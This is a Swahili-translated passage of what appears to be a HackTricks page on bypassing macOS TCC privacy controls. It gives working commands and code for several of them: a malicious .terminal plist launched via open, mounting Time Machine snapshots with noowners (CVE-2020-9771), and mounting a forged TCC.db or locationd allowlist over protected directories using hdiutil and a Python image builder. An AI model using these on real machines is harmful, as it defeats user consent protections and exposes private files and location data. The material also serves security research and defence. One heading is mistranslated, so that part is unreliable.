## <span class="translation-source-anchor" id="by-open-invocations"></span>Kupitia miito ya open

Inawezekana kuita **`open`** hata ukiwa ndani ya sandbox

### <span class="translation-source-anchor" id="terminal-scripts"></span>Hati za Terminal

Ni jambo la kawaida kabisa kuipa Terminal **Ufikiaji Kamili wa Diski (FDA)**, angalau kwenye kompyuta zinazotumiwa na watu wa teknolojia. Pia inawezekana kuita hati za **`.terminal`** kupitia Terminal.

Hati za **`.terminal`** ni faili za plist kama hii, zenye amri ya kutekeleza kwenye ufunguo wa **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Programu inaweza kuandika hati ya Terminal mahali kama /tmp na kuizindua kwa amri kama hii:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Kwa kupachika

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - kupita TCC na upandishaji wa haki kupitia mount_apfs

**Mtumiaji yeyote** (hata asiye na mapendeleo) anaweza kuunda na kupachika nakala ya Time Machine, kisha **kufikia faili ZOTE** za nakala hiyo.\
Kitu **pekee kinachohitaji mapendeleo** ni kwamba programu inayotumika (kama vile `Terminal`) iwe na **Ufikiaji Kamili wa Diski** (FDA) (`kTCCServiceSystemPolicyAllfiles`), ambao lazima upewe na msimamizi.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Maelezo ya kina zaidi yanaweza [**kupatikana kwenye ripoti ya awali**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 & CVE-2021-30808 - Kupachika juu ya faili ya TCC

Hata kama faili ya hifadhidata ya TCC imelindwa, iliwezekana **kupachika faili mpya ya TCC.db juu ya saraka** :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Tazama **unyonyaji kamili** kwenye [**maelezo ya awali**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Kama ilivyoelezwa kwenye [maelezo ya awali](https://www.kandji.io/blog/macos-audit-story-part2), CVE hii ilitumia vibaya `diskarbitrationd`.<sup>[[16]](#references)</sup>

Chaguo la kukokotoa `DADiskMountWithArgumentsCommon` kutoka kwenye mfumo wa umma wa `DiskArbitration` lilifanya ukaguzi wa usalama. Hata hivyo, inawezekana kuukwepa kwa kuita moja kwa moja `diskarbitrationd` na hivyo kutumia vipengele vya `../` kwenye njia na viungo vya kiishara.

Hii ilimwezesha mshambulizi kupachika chochote mahali popote, ikiwemo juu ya hifadhidata ya TCC, kwa sababu ya ruhusa `com.apple.private.security.storage-exempt.heritable` ya `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>utambuzi wa usemi kiotomatiki

Zana ya **`/usr/sbin/asr`** iliwezesha kunakili diski nzima na kuipachika mahali pengine, na hivyo kukwepa ulinzi wa TCC.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 - Huduma za Mahali

Huduma za Mahali **hazihifadhiwi** katika hifadhidata ya TCC kama huduma nyingine. Hudhibitiwa na `locationd`, ambayo huweka orodha yake ya kuruhusu katika **`/var/db/locationd/clients.plist`**:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Kila ingizo hutambuliwa kwa mteja (Kitambulisho cha kifurushi au njia ya faili ya programu) na huwa na sehemu kama vile `Authorized`, `BundleId`, `Executable` na `Registered`.<sup>[[4]](#references)</sup>

Faili ya `clients.plist` yenyewe inalindwa na Sandbox/TCC na haiwezi kuhaririwa hata ukiwa root — lakini **saraka ya `/var/db/locationd/` haikulindwa dhidi ya kupachikwa**. Kwa hiyo, mshambulizi anayeendesha mfumo kama root angeweza kuunda taswira ya diski iliyo na faili yake ya `clients.plist` (ambamo programu yake imewekwa alama ya `Authorized`), kuipachika juu ya saraka hiyo, na kuwasha upya `locationd` ili orodha hiyo ya kughushi ya kuruhusu ianze kutumika.<sup>[[3]](#references)</sup>

> [!TIP]
> Huu ni muundo uleule kama mbinu za kukwepa TCC za `hdiutil`/`mount` zilizo hapo juu: *faili* inalindwa, lakini *saraka ilipo* hailindwi, kwa hiyo unabadilisha saraka nzima badala ya faili.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Kupitia programu zinazoanzishwa wakati wa kuwasha


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Kupitia grep

Mara kadhaa, faili huhifadhi taarifa nyeti kama vile barua pepe, nambari za simu, ujumbe... katika maeneo yasiyolindwa (jambo ambalo Apple hulichukulia kuwa udhaifu).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Mibofyo Bandia

Hii haifanyi kazi tena, lakini [**ilifanya kazi zamani**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1)**:**

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Njia nyingine inayotumia [**matukio ya CoreGraphics**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [CVE-2020–9934: Kukwepa mfumo wa macOS Transparency, Consent, and Control (TCC)](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Kukwepa ulinzi wa faragha ya mtumiaji wa TCC ya macOS kwa bahati mbaya na kwa makusudi](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 - Kukwepa Huduma za Mahali za TCC (ripoti ya awali)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Carmen Sandiego yuko wapi duniani: Kutumia vibaya Huduma za Mahali kwenye macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs - CVE-2024-44131: Njia ya kukwepa TCC inaiba data kutoka iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite - `test_sqllog.c` (vigeu vya mazingira vya SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple - Ruhusu haki ya kutumia vigeu vya mazingira vya DYLD](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company - Uthibitishaji wa notarization: runtime iliyoimarishwa](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [Udhaifu wa siku sifuri wa kukwepa TCC wagunduliwa katika programu hasidi ya XCSSET](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: "Kinachotokea kwenye Mac yako, hubaki kwenye iCloud ya Apple?!" - Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Udhaifu mpya wa macOS, "powerdir," unaweza kusababisha ufikiaji usioidhinishwa wa data ya mtumiaji](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Badilisha saraka ya nyumbani na ukwepe TCC, yaani CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Cheza muziki na ukwepe TCC, yaani CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Jinsi ya kumwibia mbweha (Firefox)](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 - Kukwepa TCC kwa kutumia Telegram kwenye macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji - Kufichua udhaifu wa Apple: Ukaguzi wa diskarbitrationd na storagekitd, Sehemu ya 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle - Objective by the Sea v2.0: Mibofyo ya kuigiza na vidhibiti vya matukio vya CoreGraphics](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking - Uthibitisho wa dhana](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow - Kuweka vigezo vya mazingira kwenye OS X](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit - CVE-2020-9771: Kukwepa TCC na kupandisha mapendeleo kwa kutumia mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit - CVE-2021-30808: Kukwepa TCC kwa kupachika juu ya hifadhidata ya TCC](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Njia 20+ za kukwepa mifumo ya faragha ya macOS](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Ushindi wa kishindo dhidi ya TCC - Njia 20+ MPYA za kukwepa mifumo ya faragha ya MacOS](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Kutoka Spotlight hadi Apple Intelligence — Kutumia vibaya 0day ili kuiba data inayochochea AI ya macOS](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
